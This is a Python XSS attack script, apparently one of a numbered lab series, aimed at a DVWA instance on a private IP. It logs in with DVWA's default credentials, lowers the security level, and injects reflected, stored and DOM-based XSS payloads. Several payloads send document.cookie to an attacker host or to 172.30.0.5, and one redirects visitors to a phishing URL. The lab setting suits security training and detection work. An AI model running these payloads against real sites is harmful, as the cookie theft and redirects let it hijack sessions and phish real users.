#!/usr/bin/env python3
# 9. XSS Attack - Cross-Site Scripting payload injection
# Targets DVWA XSS (Reflected + Stored, low security)
import urllib.request
import urllib.parse
import re
import time
from datetime import datetime

TARGET = "http://172.30.0.20"
LOG_FILE = "/tmp/attack_logs/xss.log"

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<script>fetch('http://attacker/steal?c='+document.cookie)</script>",
    "<script>document.location='http://attacker/phish?ref='+document.referrer</script>",
    "<body onload=alert('XSS')>",
    "<iframe src=javascript:alert(1)>",
    "'; alert(1); //",
    "\"><script>alert(document.cookie)</script>",
    "<script>var i=new Image();i.src='http://172.30.0.5/c?'+document.cookie;</script>",
]

def log(msg):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{ts}] {msg}"
    with open(LOG_FILE, "a") as f:
        f.write(line + "\n")
    print(line)

def get_session():
    cj = urllib.request.HTTPCookieProcessor()
    opener = urllib.request.build_opener(cj)
    
    # Get login page
    resp = opener.open(f"{TARGET}/login.php")
    body = resp.read().decode(errors='ignore')
    
    token_match = re.search(r'user_token.*?value="([^"]+)"', body)
    token = token_match.group(1) if token_match else ""
    
    # Login
    data = urllib.parse.urlencode({
        "username": "admin",
        "password": "password",
        "Login": "Login",
        "user_token": token
    }).encode()
    opener.open(f"{TARGET}/login.php", data=data)
    
    # Set low security
    sec_data = urllib.parse.urlencode({
        "security": "low",
        "seclev_submit": "Submit",
        "user_token": token
    }).encode()
    opener.open(f"{TARGET}/security.php", data=sec_data)
    
    return opener

log(f"START xss attack: {len(XSS_PAYLOADS)} payloads")

opener = get_session()

# Attack 1: Reflected XSS (GET parameter injection)
for i, payload in enumerate(XSS_PAYLOADS[:5]):
    encoded = urllib.parse.quote(payload)
    url = f"{TARGET}/vulnerabilities/xss_r/?name={encoded}"
    try:
        resp = opener.open(url)
        log(f"Reflected XSS #{i}: payload sent ({len(payload)} chars), HTTP {resp.status}")
    except Exception as e:
        log(f"Reflected XSS #{i}: error - {e}")
    time.sleep(0.5)

# Attack 2: Stored XSS (POST to guestbook)
for i, payload in enumerate(XSS_PAYLOADS[5:], 5):
    resp = opener.open(f"{TARGET}/vulnerabilities/xss_s/")
    body = resp.read().decode(errors='ignore')
    token_match = re.search(r'user_token.*?value="([^"]+)"', body)
    token = token_match.group(1) if token_match else ""
    
    data = urllib.parse.urlencode({
        "txtName": f"Attacker{i}",
        "mtxMessage": payload,
        "btnSign": "Sign+Guestbook",
    }).encode()
    
    try:
        resp = opener.open(f"{TARGET}/vulnerabilities/xss_s/?user_token={token}", data=data)
        log(f"Stored XSS #{i}: payload injected, HTTP {resp.status}")
    except Exception as e:
        log(f"Stored XSS #{i}: error - {e}")
    time.sleep(0.5)

# Phase 3: DOM-based XSS via URL fragment
for i, payload in enumerate(XSS_PAYLOADS[3:7], 3):
    encoded = urllib.parse.quote(payload)
    url = f"{TARGET}/vulnerabilities/xss_d/?default=English#{encoded}"
    try:
        resp = opener.open(url)
        log(f"DOM XSS: payload sent, HTTP {resp.status}")
    except Exception as e:
        log(f"DOM XSS: error - {e}")
    time.sleep(0.5)

log(f"END xss attack: completed {len(XSS_PAYLOADS)} payload deliveries")
